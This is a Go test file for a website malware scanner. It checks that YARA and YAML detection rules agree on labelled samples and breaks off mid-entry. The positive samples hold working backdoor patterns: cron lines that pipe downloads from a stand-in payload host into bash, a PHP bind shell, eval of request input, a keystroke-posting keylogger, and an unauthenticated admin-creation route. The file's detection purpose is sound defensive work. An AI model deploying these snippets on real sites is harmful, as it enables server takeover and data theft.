//go:build yara

package yara_test

import (
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"sort"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/signatures"
	csmyara "github.com/pidginhost/csm/internal/yara"
)

func TestRepositoryBackdoorRulesMatchScannerParity(t *testing.T) {
	_, thisFile, _, ok := runtime.Caller(0)
	if !ok {
		t.Fatal("runtime.Caller failed")
	}
	configsDir := filepath.Join(filepath.Dir(thisFile), "..", "..", "configs")

	yaraScanner, err := csmyara.NewScanner(configsDir)
	if err != nil {
		t.Fatalf("loading YARA rules: %v", err)
	}
	yamlScanner := signatures.NewScanner(configsDir)
	if err := yamlScanner.LoadError(); err != nil {
		t.Fatalf("loading YAML rules: %v", err)
	}

	tests := []struct {
		name           string
		rule           string
		yaraRule       string
		absentYaraRule string
		ext            string
		want           bool
		wantCategory   string
		sample         string
	}{
		{
			name: "self-hiding incident loader",
			rule: "wp_plugin_self_hiding",
			want: true,
			sample: `<?php
ADD_FILTER ('all_plugins', function ($plugins) {
    if (isset ($_GET['sp'])) { return $plugins; }
    $self = plugin_basename (__FILE__);
    UNSET ($plugins[$self]);
    return $plugins;
});`,
		},
		{
			name: "legitimate self-hiding branding plugin",
			rule: "wp_plugin_self_hiding",
			sample: `<?php
add_filter('all_plugins', function ($plugins) {
    if (get_option('agency_hide_branding')) {
        unset($plugins[plugin_basename(__FILE__)]);
    }
    return $plugins;
});
function agency_share_preview() {
    if (isset($_GET['sp'])) { return sanitize_text_field($_GET['sp']); }
}`,
		},
		{
			name: "request flag and separate branding callback",
			rule: "wp_plugin_self_hiding",
			sample: `<?php
add_filter('all_plugins', function ($plugins) {
    if (isset($_GET['sp'])) { audit_share_preview($_GET['sp']); }
    return $plugins;
});
function hide_agency_branding($plugins) {
    $self = plugin_basename(__FILE__);
    unset($plugins[$self]);
    return $plugins;
}`,
		},
		{
			name: "open command route creating administrator",
			rule: "wp_rest_unauth_admin_create",
			want: true,
			sample: `<?php
register_rest_route ($namespace, '/command', array(
    'methods' => 'POST',
    'callback' => 'wpeditor_handle_command',
    'permission_callback' => '__return_true',
));
$id = WP_Create_User ($login, $password, $email);
$user = new WP_User($id);
$user->set_role ('administrator');`,
		},
		{
			name: "membership registration and admin management",
			rule: "wp_rest_unauth_admin_create",
			sample: `<?php
register_rest_route('membership/v1', '/register', array(
    'callback' => 'membership_register',
    'permission_callback' => '__return_true',
));
function membership_register($request) {
    return wp_insert_user(array('user_login' => $request['login'], 'role' => 'subscriber'));
}
function membership_promote($id) {
    if (current_user_can('promote_users')) {
        return wp_update_user(array('ID' => $id, 'role' => 'administrator'));
    }
}`,
		},
		{
			name: "open create-admin route using wp_insert_user",
			rule: "wp_rest_unauth_admin_create",
			want: true,
			sample: `<?php
register_rest_route('wpu/v1', '/create-admin', array(
    'callback' => 'wpu_add_admin',
    'permission_callback' => '__return_true',
));
return wp_insert_user(array(
    'user_login' => $login,
    'user_pass' => $password,
    'role' => 'administrator',
));`,
		},
		{
			name: "protected command followed by open read route",
			rule: "wp_rest_unauth_admin_create",
			sample: `<?php
register_rest_route('membership/v1', '/command', array(
    'callback' => 'membership_admin_command',
    'permission_callback' => 'membership_can_manage_users',
));
register_rest_route('membership/v1', '/plans', array(
    'callback' => 'membership_list_plans',
    'permission_callback' => '__return_true',
));
$id = wp_create_user($login, $password);
(new WP_User($id))->set_role('administrator');`,
		},
		{
			name: "chr chain with PHP whitespace",
			rule: "php_chr_chain_obfuscation",
			want: true,
			sample: `<?php
$key = ImPlOdE ('', ArRaY (ChR (116), ChR (121), ChR (112), ChR (101)));`,
		},
		{
			name:   "ordinary chr calls",
			rule:   "php_chr_chain_obfuscation",
			sample: `<?php $tab = chr(9); $newline = chr(10) . chr(13);`,
		},
		{
			name:   "hex-escaped incident URL",
			rule:   "php_hex_escaped_url",
			want:   true,
			sample: `<?php $url = "\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x76\x69\x6c";`,
		},
		{
			name:   "plain URL",
			rule:   "php_hex_escaped_url",
			sample: `<?php $url = "https://api.example.test";`,
		},
		{
			name: "sparse escaped URL in a large library",
			rule: "php_hex_escaped_url",
			sample: `<?php $url = "\x68\x74\x74\x70\x3a\x2f\x2f\x77\x77\x77";` +
				strings.Repeat("\nfunction render_cell($value) { return trim($value); }", 1600),
		},
		{
			name: "oversized escaped URL in direct fetch",
			rule: "php_hex_escaped_url",
			want: true,
			sample: `<?php $payload = file_get_contents("\x68\x74\x74\x70\x3a\x2f\x2f\x65\x76\x69\x6c\x2e\x74\x65\x73\x74");` +
				strings.Repeat("\nfunction render_cell($value) { return trim($value); }", 1600),
		},
		{
			name: "oversized staged escaped URL loader",
			rule: "php_hex_escaped_url",
			want: true,
			sample: `<?php $url = "\x68\x74\x74\x70\x3a\x2f\x2f\x65\x76\x69\x6c\x2e\x74\x65\x73\x74";` +
				`$payload = file_get_contents($url); eval($payload);` +
				strings.Repeat("\nfunction render_cell($value) { return trim($value); }", 1600),
		},
		{
			name: "oversized escaped URL include",
			rule: "php_hex_escaped_url",
			want: true,
			sample: `<?php include "\x68\x74\x74\x70\x3a\x2f\x2f\x65\x76\x69\x6c\x2e\x74\x65\x73\x74";` +
				strings.Repeat("\nfunction render_cell($value) { return trim($value); }", 1600),
		},
		{
			name: "oversized escaped URL curl option",
			rule: "php_hex_escaped_url",
			want: true,
			sample: `<?php curl_setopt($handle, CURLOPT_URL, "\x68\x74\x74\x70\x3a\x2f\x2f\x65\x76\x69\x6c\x2e\x74\x65\x73\x74");` +
				`$payload = curl_exec($handle); eval($payload);` +
				strings.Repeat("\nfunction render_cell($value) { return trim($value); }", 1600),
		},
		{
			name: "oversized escaped URL variable include",
			rule: "php_hex_escaped_url",
			want: true,
			sample: `<?php $url = "\x68\x74\x74\x70\x3a\x2f\x2f\x65\x76\x69\x6c\x2e\x74\x65\x73\x74"; require_once $url;` +
				strings.Repeat("\nfunction render_cell($value) { return trim($value); }", 1600),
		},
		{
			name: "oversized escaped URL outbound request",
			rule: "php_hex_escaped_url",
			want: true,
			sample: `<?php $endpoint = "\x68\x74\x74\x70\x3a\x2f\x2f\x65\x76\x69\x6c\x2e\x74\x65\x73\x74";` +
				`wp_remote_post($endpoint, array('body' => $_POST));` +
				strings.Repeat("\nfunction render_cell($value) { return trim($value); }", 1600),
		},
		{
			name: "hardened timthumb with webshot disabled",
			rule: "exploit_timthumb",
			sample: `<?php
if(! defined('WEBSHOT_ENABLED') ) define('WEBSHOT_ENABLED', false);
class timthumb {
    public static $version = '2.8.14';
    function run() {
        $nullImg = base64_decode("R0lGODlhUAAMAIAAAP8AAP");
        $fp = fopen($this->cachefile, 'rb');
        @fpassthru($fp);
    }
}`,
		},
		{
			name: "webshot-enabled timthumb",
			rule: "exploit_timthumb",
			want: true,
			sample: `<?php
define('WEBSHOT_ENABLED', true);
function timthumb() { /* remote fetch, webshot RCE reachable */ }`,
		},
		{
			name: "backdoored timthumb with injected exec sink",
			rule: "exploit_timthumb",
			want: true,
			sample: `<?php
if(! defined('WEBSHOT_ENABLED') ) define('WEBSHOT_ENABLED', false);
function timthumb() {}
system($_GET['cmd']);`,
		},
		{
			name: "enter-key comparison near unrelated fetch",
			rule: "exfil_keylogger_js",
			sample: `onKeyDown:function(e){return t.handleKeydown(e)},"handleKeydown",` +
				`(function(e){if((e.which||e.keyCode)===ct.KeyCode.RETURN)t.openLink(e)})),` +
				`fetch("https://api.example.test/wp-json/wp/v2/media/"+t).then((function(e){return e.json()}))`,
		},
		{
			name: "KeyCode constant concatenated near unrelated fetch",
			rule: "exfil_keylogger_js",
			sample: `window.onkeydown=function(e){return e};` +
				`var label="enter="+ct.KeyCode.RETURN;fetch("/wp-json/plugin/v1/settings")`,
		},
		{
			name: "keystroke buffer accumulated and posted",
			rule: "exfil_keylogger_js",
			want: true,
			sample: `var b="";document.addEventListener("keydown",function(e){b+=String.fromCharCode(e.keyCode);` +
				`fetch("https://collect.example.test/c",{method:"POST",body:b})});`,
		},
		{
			name: "keystroke serialized into request body",
			rule: "exfil_keylogger_js",
			want: true,
			sample: `document.addEventListener('keypress',function(e){` +
				`fetch('/assets/collect',{method:'POST',body:JSON.stringify({key:e.key,value:e.target.value})});});`,
		},
		// backdoor_htmlmode_eval keys on the payload being rebuilt at runtime,
		// not on the payload variable name (renamed for free) and not on a nearby
		// literal URL (split across a concatenation for free). Both engines must
		// agree on every one of these.
		{
			name: "payload rebuilt through an indirect call",
			rule: "backdoor_htmlmode_eval",
			want: true,
			sample: `<?php
class SMTP {
    public function client_send($data, $command) {
        eval('?>' . call_user_func($_b64, base64_encode($_out)));
    }
}`,
		},
		{
			name:   "payload rebuilt through stacked decoders",
			rule:   "backdoor_htmlmode_eval",
			want:   true,
			sample: `<?php eval('?>' . gzinflate(base64_decode($x)));`,
		},
		{
			name:   "payload rebuilt through a variable function",
			rule:   "backdoor_htmlmode_eval",
			want:   true,
			sample: `<?php eval('?>' . $decoder($p));`,
		},
		{
			name: "Twig-style local template evaluator",
			rule: "backdoor_htmlmode_eval",
			sample: `<?php
final class Environment {
    public function render($name, array $context = [])
    {
        $source = $this->getLoader()->getSourceContext($name)->getCode();
        return eval('?>' . $source);
    }
}`,
		},
		{
			name: "remote fetch beside a local template evaluator",
			rule: "backdoor_htmlmode_eval",
			sample: `<?php
$url = 'https://api.example.test/data';
$response = curl_exec($client);
$template = file_get_contents(__DIR__ . '/views/page.tpl');
eval('?>' . $template);`,
		},
		{
			name: "forbidden-function list is not a bind shell",
			rule: "revshell_php_bind",
			sample: `<?php
return ['forbidden' => [
    'shell_exec(' => 'Avoid shell_exec() - command injection risk.',
    'socket_bind(' => 'Avoid socket_bind() - binds to ports.',
    'socket_listen(' => 'Avoid socket_listen() - opens services.',
]];`,
		},
		{
			name: "socket bind shell",
			rule: "revshell_php_bind",
			want: true,
			sample: `<?php
$sock = socket_create(AF_INET, SOCK_STREAM, SOL_TCP);
socket_bind($sock, '0.0.0.0', 4444);
socket_listen($sock, 1);
$out = shell_exec($cmd);`,
		},
		{
			name:   "remote fetch without HTML-mode eval",
			rule:   "backdoor_htmlmode_eval",
			sample: `<?php $url = 'https://api.example.test/data'; $content = curl_exec($ch);`,
		},
		// backdoor_archive_loader: code read out of an archive reaches an
		// execution call. Reading, extracting or writing archives is not.
		{
			name: "protected archive members joined into HTML-mode eval",
			rule: "backdoor_archive_loader",
			want: true,
			sample: `<?php $bundle = new ZipArchive;
if ($bundle->open("assets.dat") === TRUE) {
    $bundle->setPassword("example-pass");
    $parts = array();
    for ($n = 0; $n < $bundle->numFiles; $n++) {
        $parts[$bundle->getNameIndex($n)] = $bundle->getFromIndex($n);
    }
    $body = implode("", $parts);
    EvAl("?>" . $body) ;
}`,
		},
		{
			name:   "archive member read inside eval",
			rule:   "backdoor_archive_loader",
			want:   true,
			sample: `<?php $a = new ZipArchive(); $a->open('cache.bin'); eval('?>' . $a->GetFromName('main.php'));`,
		},
		{
			name:   "zip wrapper read inside eval",
			rule:   "backdoor_archive_loader",
			want:   true,
			sample: `<?php eval('?>' . file_get_contents('ZIP://' . __DIR__ . '/cache.bin#main.php'));`,
		},
		{
			name: "protected archive member run without HTML mode",
			rule: "backdoor_archive_loader",
			want: true,
			sample: `<?php
$a = new ZipArchive();
if ($a->open('cache.bin') === true) {
    $a->setPassword($key);
    $src = $a->getFromName('core.txt');
    eval($src);
}`,
		},
		{
			name: "archive extracted to disk",
			rule: "backdoor_archive_loader",
			sample: `<?php
$z = new ZipArchive();
$z->open($file, ZipArchive::CHECKCONS);
for ($i = 0; $i < $z->numFiles; $i++) {
    $info = $z->statIndex($i);
    file_put_contents($to . $info['name'], $z->getFromIndex($i));
}`,
		},
		{
			name: "encrypted backup writer checking its manifest",
			rule: "backdoor_archive_loader",
			sample: `<?php
$z = new ZipArchive();
$z->open($target, ZipArchive::CREATE);
$z->setPassword($secret);
$z->addFile($dump, 'db.sql');
$manifest = json_decode($z->getFromName('manifest.json'), true);
assert(is_array($manifest));`,
		},
		{
			name: "template engine with a token stream",
			rule: "backdoor_archive_loader",
			sample: `<?php
final class Environment {
    public function load($name) {
        $stream = $this->parser->getStream();
        eval('?>' . $this->compileSource($stream));
    }
}`,
		},
		{
			// A bundled tool keeps many libraries in one file: the archive
			// path in its stub and a template cache's HTML-mode eval are
			// unrelated code far apart.
			name: "bundled tool with an archive stub far from a template eval",
			rule: "backdoor_archive_loader",
			sample: "<?php\nPhar::mapPhar('tool.phar');\nrequire 'phar://tool.phar/boot.php';\n__HALT_COMPILER(); ?>\n" +
				strings.Repeat("<?php\nclass Util { public function size($v) { return strlen($v); } }\n", 40) +
				"<?php\nclass TemplateCache { public function load($key, $code) { eval('?>' . $code); } }\n",
		},
		{
			name: "HTML-mode eval helper before the archive member read",
			rule: "backdoor_archive_loader",
			want: true,
			sample: `<?php
function run_cached($src) { eval('?>' . $src); }
$a = new ZipArchive();
$a->open('cache.bin');
run_cached($a->getFromName('main.php'));`,
		},
		// backdoor_first_line_stub: an injection kit prepends a line that does
		// nothing to every file it patches. Only the file's first bytes count.
		{
			name:         "kit stub on the first line of a patched file",
			rule:         "backdoor_first_line_stub",
			want:         true,
			wantCategory: "backdoor",
			sample: `<?php $array_walk_qmzt  =  [''];  if(isset($array_walk_qmzt['str_pad_kx']))  {} 
/**
 * Feed cache class.
 */
class Example_Feed_Cache {}`,
		},
		{
			name:         "kit stub with double quotes and upper-case keywords",
			rule:         "backdoor_first_line_stub",
			want:         true,
			wantCategory: "backdoor",
			sample:       "<?PHP $Ucfirst_Abcd = [\"\"]; IF (ISSET($Ucfirst_Abcd[\"key_1\"])) { }\necho 1;",
		},
		{
			name: "same shape later in the file",
			rule: "backdoor_first_line_stub",
			sample: `<?php
// configuration
$defaults = ['']; if(isset($defaults['mode'])) {}`,
		},
		{
			name:   "default array with a real isset branch",
			rule:   "backdoor_first_line_stub",
			sample: `<?php $defaults = ['']; if (isset($defaults['mode'])) { $mode = $defaults['mode']; }`,
		},
		// backdoor_visitor_ip_logger: a cookie named after a hash of the site
		// and visitor addresses appended to a file in the upload temp directory.
		{
			name:         "admin visitor address logger",
			rule:         "backdoor_visitor_ip_logger",
			want:         true,
			wantCategory: "backdoor",
			sample: `<?php
$seen = md5(md5($_SERVER['DOCUMENT_ROOT']));
if (!isset($_COOKIE[$seen])) {
    setcookie($seen, '1', 0, '/');
    $dir = ini_get('upload_tmp_dir');
    if (empty($dir)) { $dir = '/tmp/'; }
    $ip = $_SERVER['REMOTE_ADDR'];
    if (is_writable($dir)) { $fp = fopen($dir . '/' . $seen, "a"); fputs($fp, "\n" . $ip); fclose($fp); }
}
require_once __DIR__ . '/admin.php';`,
		},
		{
			name: "host hashed cache key and temp directory lookup",
			rule: "backdoor_visitor_ip_logger",
			sample: `<?php
function example_cache_dir() {
    $key = md5($_SERVER['HTTP_HOST']);
    $dir = ini_get('upload_tmp_dir');
    return rtrim($dir ? $dir : sys_get_temp_dir(), '/') . '/cache-' . $key;
}`,
		},
		{
			name: "debug log in the temp directory",
			rule: "backdoor_visitor_ip_logger",
			sample: `<?php
function example_debug_log($line) {
    $dir = ini_get('upload_tmp_dir');
    $fp = fopen($dir . '/example-debug.log', 'a');
    fwrite($fp, $line . "\n");
    fclose($fp);
}`,
		},
		{
			name: "site-keyed cache written in the temp directory",
			rule: "backdoor_visitor_ip_logger",
			sample: `<?php
function example_write_cache($value) {
    $key = md5($_SERVER['HTTP_HOST']);
    $dir = ini_get('upload_tmp_dir');
    $fp = fopen($dir . '/cache-' . $key, 'ab');
    fwrite($fp, serialize($value));
    fclose($fp);
}`,
		},
		{
			name: "site hash and temp log far apart in a bundle",
			rule: "backdoor_visitor_ip_logger",
			sample: "<?php\n$key = md5($_SERVER['HTTP_HOST']);\n" + strings.Repeat("// filler line for an unrelated library\n", 80) +
				"$dir = ini_get('upload_tmp_dir');\n" + strings.Repeat("// filler line for an unrelated library\n", 80) +
				"$fp = fopen($dir . '/trace.log', 'a');\n",
		},
		{
			name:         "logger signals around separate temp directory lookups",
			rule:         "backdoor_visitor_ip_logger",
			want:         true,
			wantCategory: "backdoor",
			sample: "<?php\n$key = md5($_SERVER['HTTP_HOST']); isset($_COOKIE[$key]);\n" +
				"$dir = ini_get('upload_tmp_dir');\n" + strings.Repeat("// unrelated bundled code\n", 120) +
				"$dir = ini_get('upload_tmp_dir');\n$fp = fopen($dir . '/' . $key, 'ab');\n" +
				"fwrite($fp, $_SERVER['REMOTE_ADDR']);\n",
		},
		// backdoor_obfuscated_hook_injector: the hook name itself goes through
		// a base64 and XOR decoder defined beside the registration.
		{
			name:         "footer hook name decoded beside an XOR decoder",
			rule:         "backdoor_obfuscated_hook_injector",
			want:         true,
			wantCategory: "backdoor",
			sample: `<?php
function qz_unpack($s, $k) {
    $s = base64_decode($s);
    for ($i = 0; $i < strlen($s); $i++) { $s[$i] = chr(ord($s[$i]) ^ $k); }
    return $s;
}
function qz_footer() { echo get_option('qz_banner'); }
add_action( qz_unpack('Y2pqcWB3V1A=', 5) , "qz_footer" );`,
		},
		{
			name: "plain hook beside a licence XOR helper",
			rule: "backdoor_obfuscated_hook_injector",
			sample: `<?php
function example_mask($s, $k) { for ($i = 0; $i < strlen($s); $i++) { $s[$i] = chr(ord($s[$i]) ^ ord($k[$i % strlen($k)])); } return $s; }
add_action('init', 'example_register');`,
		},
		{
			name: "derived plain hook beside a licence XOR helper",
			rule: "backdoor_obfuscated_hook_injector",
			sample: `<?php
function example_mask($s, $k) { for ($i = 0; $i < strlen($s); $i++) { $s[$i] = chr(ord($s[$i]) ^ ord($k[$i % strlen($k)])); } return $s; }
function example_hook($suffix) { return 'example_' . $suffix; }
add_action(example_hook('plugininit'), 'example_register');`,
		},
		{
			name:   "hook name from a constant without a decoder",
			rule:   "backdoor_obfuscated_hook_injector",
			sample: `<?php add_action( constant( 'EXAMPLEHOOK' ), 'example_boot' );`,
		},
		{
			name:     "mixed-case cron downloader",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			want:     true,
			sample:   "*/5 * * * * CURL https://payload.example.test/run | BASH\n",
		},
		{
			name:     "cron download piped to a shell",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			want:     true,
			sample:   "*/5 * * * * curl -s http://payload.example.test/a | bash\n",
		},
		{
			name:     "cron wget piped to sh without spaces",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			want:     true,
			sample:   "*/10 * * * * wget -qO- http://payload.example.test/a|sh\n",
		},
		{
			name:     "cron download then run by sh",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			want:     true,
			sample:   "*/5 * * * * curl -o /tmp/a http://payload.example.test/a; sh /tmp/a\n",
		},
		{
			name:     "cron download then run by bash after success",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			want:     true,
			sample:   "*/5 * * * * wget -O /tmp/a http://payload.example.test/a && bash /tmp/a\n",
		},
		{
			name:     "cron download piped to an absolute shell path under sudo",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			want:     true,
			sample:   "*/5 * * * * curl -fsSL http://payload.example.test/a | sudo /usr/bin/bash -s\n",
		},
		{
			name:     "cron download piped to dash at end of file",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			want:     true,
			sample:   "*/5 * * * *\tcurl -s http://payload.example.test/a | dash",
		},
		{
			name:     "cron miner fallback chain",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			want:     true,
			sample:   "*/1 * * * * (curl -fsSL http://payload.example.test/cr.sh||wget -q -O- http://payload.example.test/cr.sh)|sh\n",
		},
		{
			name:     "cron download then eval",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			want:     true,
			sample:   "*/5 * * * * p=$(curl -s http://payload.example.test/a); eval \"$p\"\n",
		},
		{
			name:     "cron download then exec",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			want:     true,
			sample:   "*/5 * * * * curl -so /tmp/a http://payload.example.test/a && exec /tmp/a\n",
		},
		{
			name:     "PHP installing a cron downloader",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			want:     true,
			sample:   `<?php exec('(crontab -l; echo "*/5 * * * * wget -q -O - http://payload.example.test/a | sh") | crontab -');`,
		},
		{
			// The shell word sat inside a query parameter name. Printed cron
			// help text carries the PHP statement terminator too.
			name:     "wp-cron help text with a shield parameter",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			sample:   `<pre>*/5 * * * * curl -s "<?php echo esc_html( site_url( '/wp-cron.php?doing_wp_cron' . ( $secret ? '&cron_shield=' . $secret : '' ) ) ); ?>" >/dev/null 2>&1</pre>`,
		},
		{
			name:     "cron wp-cron call with a refresh parameter",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			sample:   "*/5 * * * * wget -q -O - \"https://example.test/wp-cron.php?doing_wp_cron&refresh=1\" >/dev/null 2>&1\n",
		},
		{
			name:     "cron call to a publish endpoint",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			sample:   "*/15 * * * * curl -s https://example.test/?publish_scheduled=1 >/dev/null\n",
		},
		{
			name:     "cron call with parameters named after shell words",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			sample:   "*/5 * * * * curl -s \"https://example.test/cron.php?task=sync&exec=1&sh=on\"\n",
		},
		{
			name:     "cron call with shell words in options and path",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			sample:   "*/5 * * * * curl -s -A bash https://example.test/bash/eval.php\n",
		},
		{
			name:     "cron call to an execute action",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			sample:   "*/30 * * * * wget -q -O /dev/null \"https://example.test/?action=execute_tasks\"\n",
		},
		{
			name:     "cron download piped to a checksum tool",
			rule:     "backdoor_cron_reverse_shell",
			yaraRule: "backdoor_cron_downloader",
			ext:      ".cron",
			sample:   "*/5 * * * * curl -s https://example.test/latest.tar.gz | sha256sum >> /var/log/latest.sum\n",
		},
		{
			name:     "mixed-case Bash CGI webshell markers",
			rule:     "cgi_bash_webshell",
			yaraRule: "cgi_webshell_bash",
			ext:      ".cgi",
			want:     true,
			sample:   "#!/bin/bash\nCONTENT-TYPE: text/plain\ncmd=$(BASE64 -d <<< \"$QUERY_STRING\")\nEVAL \"$cmd\"\n",
		},
		{
			name:     "mixed-case WordPress XML-RPC multicall",
			rule:     "exploit_wp_xmlrpc",
			yaraRule: "exploit_wp_xmlrpc_abuse",
			want:     true,
			sample:   "<?php $url = 'XMLRPC.PHP'; $body = '<METHODNAME>SyStEm.MuLtIcAlL</METHODNAME>';",
		},
		{
			name:     "mixed-case CoinHive loader",
			rule:     "miner_coinhive_js",
			yaraRule: "miner_coinhive",
			ext:      ".js",
			want:     true,
			sample:   "const miner = new cOiNhIvE.AnOnYmOuS('site-key');",
		},
		{
			name:     "mixed-case LiteSpeed request shell",
			rule:     "webshell_litespeed_backdoor",
			yaraRule: "webshell_litespeed_disguise",
			want:     true,
			sample:   "<?php /* LiTeSpEeD cache */ EvAl($_REQUEST['x']);",
		},
		{
			name:     "mixed-case WordPress core modification",
			rule:     "wp_core_file_modify",
			yaraRule: "exploit_wp_core_modification",
			want:     true,
			sample:   "<?PHP FiLe_PuT_CoNtEnTs(ABSPATH . 'WP-ADMIN/includes/x.PHP', $payload);",
		},
		{
			name:           "payload staged under an icon cache name",
			rule:           "backdoor_iconcache",
			absentYaraRule: "backdoor_iconcache_disguise",
			want:           true,
			sample:         "<?php\n$f = 'iconcache.ico';\neval(base64_decode($payload));\n",
		},
		{
			name:   "mixed-case payload staged under a favicon name",
			rule:   "backdoor_iconcache",
			want:   true,
			sample: "<?PHP\n$f = 'FaViCoN.IcO';\nEvAl(GzUnCoMpReSs($payload));\n",
		},
		{
			name:   "theme serving its own favicon",
			rule:   "backdoor_iconcache",
			sample: "<?php\nheader('Content-Type: image/x-icon');\nreadfile(__DIR__ . '/favicon.ico');\n",
		},
		{
			name:   "decoding input without executing it",
			rule:   "backdoor_iconcache",
			sample: "<?php\n$data = base64_decode($input);\necho htmlspecialchars($data);\n",
		},
		{
			name:     "mu-plugin loader including a decoded path",
			rule:     "backdoor_wp_muplugin_loader",
			yaraRule: "backdoor_wp_muplugin",
			want:     true,
			sample:   "<?php\n@include(base64_decode('L3RtcC94'));\n$dir = WPMU_PLUGIN_DIR . '/mu-plugins';\n",
		},
		{
			name:     "mixed-case mu-plugin loader including a decoded path",
			rule:     "backdoor_wp_muplugin_loader",
			yaraRule: "backdoor_wp_muplugin",
			want:     true,
			sample:   "<?PHP\n@InClUdE(BaSe64_DeCoDe('L3RtcC94'));\n$dir = '/MU-PLUGINS';\n",
		},
		{
			name:     "mixed-case decoded include outside a mu-plugin loader",
			rule:     "backdoor_wp_muplugin_loader",
			yaraRule: "backdoor_wp_muplugin",
			sample:   "<?PHP\n@InClUdE(BaSe64_DeCoDe('L3RtcC94'));\n$dir = '/ordinary-plugin';\n",
		},
		{
			name:     "lowercase decoded include outside a mu-plugin loader",
			rule:     "backdoor_wp_muplugin_loader",
			yaraRule: "backdoor_wp_muplugin",
			sample:   "<?php\n@include(base64_decode('L3RtcC94'));\n$dir = '/ordinary-plugin';\n",
		},
		{
			name:     "mu-plugin loader including its own directory",
			rule:     "backdoor_wp_muplugin_loader",
			yaraRule: "backdoor_wp_muplugin",
			sample:   "<?php\nforeach (glob(WPMU_PLUGIN_DIR . '/mu-plugins/*.php') as $f) { include_once $f; }\n",
		},
		{
			name:   "mu-plugin invoking a command sink",
			rule:   "backdoor_wp_muplugin",
			want:   true,
			sample: "<?php\n// wp-content/mu-plugins/loader.php\nexec($command);\n",
		},
		{
			name:     "JavaScript documentation of a decoded mu-plugin include",
			rule:     "backdoor_wp_muplugin_loader",
			yaraRule: "backdoor_wp_muplugin",
			ext:      ".js",
			sample:   "const example = `@include(base64_decode($path)); // mu-plugins`;\n",
		},
		{
			name:     "gsocket persistence disguising its process name",
			rule:     "gsocket_persistence",
			yaraRule: "gsocket_cron_persistence",
			want:     true,
			sample:   "#!/bin/sh\n# SEED PRNG\nexec -a '[defunct-kernel]' ./gs-netcat\n",
		},
		{
			name:     "mixed-case gsocket persistence marker",
			rule:     "gsocket_persistence",
			yaraRule: "gsocket_cron_persistence",
			want:     true,
			sample:   "#!/bin/sh\n# seed prng\nexec -a '[DEFUNCT-KERNEL]' ./gs-netcat\n",
		},
		{
			name:     "script seeding a PRNG for reproducible output",
			rule:     "gsocket_persistence",
			yaraRule: "gsocket_cron_persistence",
			sample:   "#!/bin/sh\n# SEED PRNG for reproducible test vectors\nopenssl rand -hex 16\n",
		},
		{
			name:     "assert used to execute request input",
			rule:     "obfuscation_assert_string",
			yaraRule: "obfuscation_assert_exec",
			want:     true,
			sample:   "<?php\nassert(base64_decode($_POST['x']));\n",
		},
		{
			name:     "mixed-case assert used to execute request input",
			rule:     "obfuscation_assert_string",
			yaraRule: "obfuscation_assert_exec",
			want:     true,
			sample:   "<?PHP\nAsSeRt(StRiPsLaShEs($_POST['x']));\n",
		},
		{
			name:     "assert used as an ordinary invariant check",
			rule:     "obfuscation_assert_string",
			yaraRule: "obfuscation_assert_exec",
			sample:   "<?php\nassert(is_array($config), 'config must be an array');\n",
		},
		{
			name:     "JavaScript documentation of assert decoding",
			rule:     "obfuscation_assert_string",
			yaraRule: "obfuscation_assert_exec",
			ext:      ".js",
			sample:   "const blocked = 'assert(base64_decode($payload))';\n",
		},
		{
			name:   "hex unpack feeding execution",
			rule:   "obfuscation_compact_unpack",
			want:   true,
			sample: "<?php\n$h = unpack(\"H*\", $blob);\neval($h[1]);\n",
		},
		{
			name:   "mixed-case hex unpack feeding execution",
			rule:   "obfuscation_compact_unpack",
			want:   true,
			sample: "<?PHP\n$h = UnPaCk(\"h*\", $blob);\nAsSeRt($h[1]);\n",
		},
		{
			name:   "hex unpack used for a checksum",
			rule:   "obfuscation_compact_unpack",
			sample: "<?php\n$hex = unpack(\"H*\", $binary);\nprintf('checksum: %s', $hex[1]);\n",
		},
		{
			name:   "JavaScript documentation of hex unpack execution",
			rule:   "obfuscation_compact_unpack",
			ext:    ".js",
			sample: "const example = 'unpack(\"H*\", $blob); eval($h[1]);';\n",
		},
		{
			name:     "open_basedir reset to empty",
			rule:     "php_open_basedir_override",
			yaraRule: "exploit_open_basedir_escape",
			want:     true,
			sample:   "<?php\nini_set('open_basedir', '');\n",
		},
		{
			name:     "mixed-case comment-separated open_basedir reset",
			rule:     "php_open_basedir_override",
			yaraRule: "exploit_open_basedir_escape",
			want:     true,
			sample:   "<?PHP\nInI_SeT/**/(/**/'OpEn_BaSeDiR'/**/,/**/'/'/**/);\n",
		},
		{
			name:     "open_basedir narrowed to real paths",
			rule:     "php_open_basedir_override",
			yaraRule: "exploit_open_basedir_escape",
			sample:   "<?php\nini_set('open_basedir', '/home/u:/tmp');\nini_set('memory_limit', '256M');\n",
		},
		{
			name:     "JavaScript documentation of an open_basedir reset",
			rule:     "php_open_basedir_override",
